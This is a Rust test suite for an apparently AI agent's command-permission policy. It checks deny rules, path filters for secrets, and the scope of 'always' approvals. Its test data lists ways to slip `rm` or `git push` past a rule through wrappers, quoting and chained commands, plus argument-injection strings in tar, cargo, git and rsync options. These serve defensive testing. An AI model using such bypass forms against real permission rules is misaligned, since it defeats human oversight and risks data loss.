    }

    #[test]
    fn config_parses_and_validates() {
        #[derive(Deserialize)]
        struct Wrap {
            permissions: PermissionsConfig,
        }
        let w: Wrap = toml_like(
            r#"{"permissions": {"default": "ask", "rules": [{"tool": "bash", "pattern": "cargo *", "action": "allow"}]}}"#,
        );
        assert_eq!(w.permissions.rules[0].action, Action::Allow);
        assert!(Policy::new(w.permissions, Mode::Normal).is_ok());
        let bad = cfg(&[("edit", Some("src/[a"), Action::Allow)], Action::Ask);
        let e = Policy::new(bad, Mode::Normal).err().unwrap().to_string();
        assert!(e.contains("rule 1") && e.contains("src/[a"), "{e}");
        assert!(serde_json::from_str::<PermissionsConfig>(r#"{"default": "maybe"}"#).is_err());
        assert!(serde_json::from_str::<PermissionsConfig>(r#"{"bogus": 1}"#).is_err());
    }

    fn toml_like<T: serde::de::DeserializeOwned>(json: &str) -> T {
        serde_json::from_str(json).unwrap()
    }

    /// Which deny rules reach a tool as a path filter.
    #[test]
    fn path_filter_carries_the_deny_rules_of_the_tool() {
        use Action::*;
        let p = Policy::new(
            cfg(
                &[
                    ("*", Some("secrets/**"), Deny),
                    ("grep", Some("**/*.pem"), Deny),
                    ("edit", Some("docs/**"), Deny),
                    ("bash", Some("rm *"), Deny),
                    ("grep", Some("src/**"), Allow),
                    ("grep", Some("tmp/**"), Ask),
                ],
                Ask,
            ),
            Mode::Normal,
        )
        .unwrap();
        // (tool, path, denied)
        for (tool, path, want) in [
            ("grep", "secrets/k", true),
            ("grep", "keys/a.pem", true),
            ("grep", "docs/a.md", false),
            ("grep", "src/a.rs", false),
            ("grep", "tmp/a", false),
            ("glob", "secrets/k", true),
            ("glob", "keys/a.pem", false),
            ("git_diff", "secrets/deep/k", true),
        ] {
            let f = p.path_filter(tool);
            assert_eq!(f.is_denied(path), want, "{tool} {path}");
        }
        let none = Policy::new(cfg(&[("bash", Some("rm *"), Deny)], Ask), Mode::Normal).unwrap();
        assert!(!none.path_filter("grep").is_denied("secrets/k"));
    }

    /// Ways of spelling `rm x` that a deny rule `rm *` must still see.
    #[test]
    fn deny_rules_see_through_wrappers_paths_and_quoting() {
        let p = Policy::new(
            cfg(&[("bash", Some("rm *"), Action::Deny)], Action::Allow),
            Mode::Normal,
        )
        .unwrap();
        let bash = |c: &str| req("bash", json!({"command": c}));
        for cmd in [
            "env -i rm x",
            "env -u HOME -C /tmp A=b rm x",
            "env -S 'rm x'",
            "nice -n 5 rm x",
            "nice -5 rm x",
            "sudo -u root rm x",
            "sudo -g wheel -u root -- rm x",
            "doas -u root rm x",
            "timeout 5 rm x",
            "timeout -s KILL -k 2 5 rm x",
            "setsid rm x",
            "setsid -w rm x",
            "stdbuf -oL rm x",
            "stdbuf -i 0 -o L rm x",
            "nohup rm x",
            "time -p rm x",
            "command rm x",
            "exec rm x",
            "exec -a name rm x",
            "busybox rm x",
            "/bin/rm x",
            "./rm x",
            "xargs rm",
            "xargs -n 1 -I {} rm {}",
            "find . -exec rm {} +",
            "find . -type f -execdir rm {} \\;",
            "find . -ok rm {} ;",
            "sudo env nice -n 1 timeout 5 /bin/rm x",
            "echo $'\\'';rm x;echo $'y'",
            "echo $'\\''; rm x; echo '",
            "bash -c $'rm x'",
            "bash -c $\"rm x\"",
            "sh -c 'xargs rm'",
            "echo hi; busybox sh -c 'sudo rm x'",
        ] {
            assert!(matches!(p.decide(&bash(cmd)), Decision::Deny(_)), "{cmd:?}");
        }
        for cmd in [
            "ls x",
            "env -i ls x",
            "nice -n 5 ls",
            "timeout 5 ls rm",
            "echo $'rm' x", // the word is `rm`, but `echo` runs
            "find . -name rm",
            "xargs ls",
        ] {
            assert_eq!(p.decide(&bash(cmd)), Decision::Allow, "{cmd:?}");
        }
    }

    /// "Always" must not turn one approved command into a family that can run anything.
    #[test]
    fn always_for_risky_programs_covers_only_the_exact_command() {
        let bash = |c: &str| req("bash", json!({"command": c}));
        // (approved, scope words that must appear, commands that must still ask,
        //  commands the grant must cover)
        let cases: &[(&str, &str, &[&str], &[&str])] = &[
            (
                "cargo build",
                "but not with `--config`",
                &[
                    "cargo build --config build.rustc-wrapper=\"/tmp/x\"",
                    "cargo build --config=x=y",
                    "cargo build -Zunstable-options",
                    "cargo build -Z unstable-options",
                    "cargo test",
                ],
                &["cargo build", "cargo build --release", "cargo -q build"],
            ),
            (
                "find . -name x",
                "only the exact simple command `find . -name x`",
                &[
                    "find . -name x -exec rm {} +",
                    "find . -name x -delete",
                    "find . -name y",
                    "find /",
                ],
                &["find . -name x"],
            ),
            (
                "xargs rm",
                "exact",
                &["xargs rm -f", "xargs ls"],
                &["xargs rm"],
            ),
            (
                "env FOO=1 make",
                "exact",
                &["env FOO=2 make", "env sh"],
                &["env FOO=1 make"],
            ),
            (
                "sudo ls",
                "exact",
                &["sudo ls -l", "sudo rm x"],
                &["sudo ls"],
            ),
            (
                "nice -n 5 make",
                "exact",
                &["nice make"],
                &["nice -n 5 make"],
            ),
            (
                "timeout 5 make",
                "exact",
                &["timeout 5 rm x"],
                &["timeout 5 make"],
            ),
            (
                "bash script.sh",
                "exact",
                &["bash -c id", "bash x.sh"],
                &["bash script.sh"],
            ),
            (
                "make test",
                "exact",
                &["make all", "make test CC=evil"],
                &["make test"],
            ),
            (
                "npm test",
                "exact",
                &["npm run evil", "npm install"],
                &["npm test"],
            ),
            (
                "npx prettier .",
                "exact",
                &["npx evil"],
                &["npx prettier ."],
            ),
            (
                "python3 -c 'print(1)'",
                "exact",
                &["python3 -c 'import os'"],
                &[],
            ),
            ("node -e 1", "exact", &["node -e 2"], &["node -e 1"]),
            (
                "git status",
                "but not with `-c`",
                &[
                    "git -c core.pager=x status",
                    "git -C /tmp status",
                    "git --exec-path=/x status",
                    "git status --exec x",
                    "git status --exec-p=/x",
                    "git status --out=f",
                    "git status -iOcmd",
                    "git config x y",
                    "git submodule foreach id",
                ],
                &["git status", "git status -s"],
            ),
            (
                "git -c a=b log",
                "exact",
                &["git -c a=c log", "git log"],
                &["git -c a=b log"],
            ),
            (
                "git config user.name x",
                "exact",
                &["git config user.name y", "git config alias.s '!sh'"],
                &["git config user.name x"],
            ),
            (
                "git submodule foreach id",
                "exact",
                &["git submodule foreach 'sh'"],
                &["git submodule foreach id"],
            ),
            (
                "tar -tf a.tar",
                "but not with",
                &[
                    "tar -tf a.tar --to-com=evil",
                    "tar -tf a.tar --checkpoint-act=exec=evil",
                    "tar -xvIcmd -f a.tar",
                ],
                &["tar -tf a.tar", "tar -tvf a.tar"],
            ),
            (
                "rsync -a a b",
                "but not with",
                &["rsync -ave ssh a b", "rsync --rsh=evil a b"],
                &["rsync -a a b", "rsync -av --exclude=x a b"],
            ),
            ("ls -la", "simple `ls ...` commands", &["lsof"], &["ls src"]),
        ];
        for (approved, scope, asks, covered) in cases {
            let p = Policy::new(PermissionsConfig::default(), Mode::Normal).unwrap();
            let r = bash(approved);
            let described = p.always_scope(&r).unwrap();
            assert!(described.contains(scope), "{approved}: {described}");
            p.allow_always(&r);
            for c in *asks {
                assert_eq!(p.decide(&bash(c)), Decision::Ask, "{approved} -> {c}");
            }
            for c in *covered {
                assert_eq!(p.decide(&bash(c)), Decision::Allow, "{approved} -> {c}");
            }
        }
    }

    /// The whole-line fallback must not fire in the middle of a word or in a quoted
    /// argument, and the denial names what matched.
    #[test]
    fn whole_line_fallback_needs_a_word_boundary() {
        let p = Policy::new(
            cfg(
                &[
                    ("bash", Some("rm *"), Action::Deny),
                    ("bash", Some("git push*"), Action::Deny),
                ],
                Action::Allow,
            ),
            Mode::Normal,
        )
        .unwrap();
        let bash = |c: &str| req("bash", json!({"command": c}));
        for cmd in [
            "terraform plan",
            "echo form x",
            "cat firm x",
            "grep -r 'rm -rf' docs",
            "grep -r \"rm x\" docs",
            "git commit -m 'document git push'",
            "echo hi; echo xgit push",
            "echo $'rm x'",
        ] {
            assert_eq!(p.decide(&bash(cmd)), Decision::Allow, "{cmd:?}");
        }
        // (command, text the denial must quote)
        for (cmd, shown) in [
            ("rm x", "rm x"),
            ("echo git push", "git push"),
            ("git rm x", "rm x"), // `rm` is a separate word here: denied, deliberately
            ("echo hi;rm x", "rm x"),
            ("(rm x)", "rm x"),
            ("echo \"$(rm x)\"", "rm x"),
            ("echo 'unterminated; rm x", "rm x"),
        ] {
            match p.decide(&bash(cmd)) {
                Decision::Deny(m) => {
                    assert!(m.contains(&format!("(matched `{shown}")), "{cmd:?}: {m}")
                }
                other => panic!("{cmd:?}: {other:?}"),
            }
        }
    }

    /// git's global options sit between `git` and the subcommand.
    #[test]
    fn deny_rules_see_past_git_global_options() {
        let p = Policy::new(
            cfg(&[("bash", Some("git push*"), Action::Deny)], Action::Allow),
            Mode::Normal,
        )
        .unwrap();
        let bash = |c: &str| req("bash", json!({"command": c}));
        for cmd in [
            "git -C . push origin",
            "git -c x=y push",
            "git -C a -c b=c --no-pager push",
            "git --git-dir=.git push",
            "git --git-dir .git --work-tree . push",
            "git --namespace=x -P push",
            "git --no-replace-objects --literal-pathspecs --bare push -u",
            "sudo git -C . push",
            "env A=1 git -c x=y push",
            "xargs git -C . push",
        ] {
            assert!(matches!(p.decide(&bash(cmd)), Decision::Deny(_)), "{cmd:?}");
        }
        for cmd in ["git -C . status", "git -c x=y log", "git -C push status"] {
            assert_eq!(p.decide(&bash(cmd)), Decision::Allow, "{cmd:?}");
        }
        // stripping never widens an allow rule
        let p = Policy::new(
            cfg(&[("bash", Some("git status*"), Action::Allow)], Action::Ask),
            Mode::Normal,
        )
        .unwrap();
        assert_eq!(p.decide(&bash("git status")), Decision::Allow);
        assert_eq!(p.decide(&bash("git -c core.pager=x status")), Decision::Ask);
    }

    #[test]
    fn rule_globs_can_ignore_case() {
        for (ci, subject, want) in [
            (true, "Secrets/K", true),
            (false, "Secrets/K", false),
            (false, "secrets/k", true),
        ] {
            let m = glob_builder("secrets/**", ci)
                .build()
                .unwrap()
                .compile_matcher();
            assert_eq!(m.is_match(subject), want, "{ci} {subject}");
        }
    }

    #[test]
    fn a_question_says_where_it_came_from() {
        use AskSource::{Default, Review, Rule as FromRule};
        let ask_rule: [(&str, Option<&str>, Action); 1] =
            [("bash", Some("git push *"), Action::Ask)];
        let cases = [
            (
                "tool default",
                req("bash", json!({"command": "make"})),
                &[][..],
                Action::Ask,
                Some(Default),
            ),
            (
                "network tool",
                req("web_fetch", json!({"url": "https://example.com"})),
                &[][..],
                Action::Allow,
                Some(Default),
            ),
            (
                "ask rule",
                req("bash", json!({"command": "git push origin x"})),
                &ask_rule[..],
                Action::Ask,
                Some(FromRule),
            ),
            (
                "allowed",
                req("bash", json!({"command": "make"})),
                &[][..],
                Action::Allow,
                None,
            ),
            (
                "read-only",
                req("read_file", json!({"path": "a"})),
                &[][..],
                Action::Ask,
                None,
            ),
        ];
        for (name, request, rules, default, want) in cases {
            let p = Policy::new(cfg(rules, default), Mode::Normal).unwrap();
            let e = p.evaluate_full(&request);
            assert_eq!(e.ask, want, "{name}");
            assert_eq!(e.decision == Decision::Ask, want.is_some(), "{name}");
        }
        // a review turn that asks about lint every time is neither
        let p = Policy::new(cfg(&[], Action::Ask), Mode::Normal).unwrap();
        p.review_lock().set(Some(LintAccess::AlwaysAsk));
        let e = p.evaluate_full(&req("lint", json!({})));
        assert_eq!((e.decision, e.ask), (Decision::Ask, Some(Review)));
    }
}
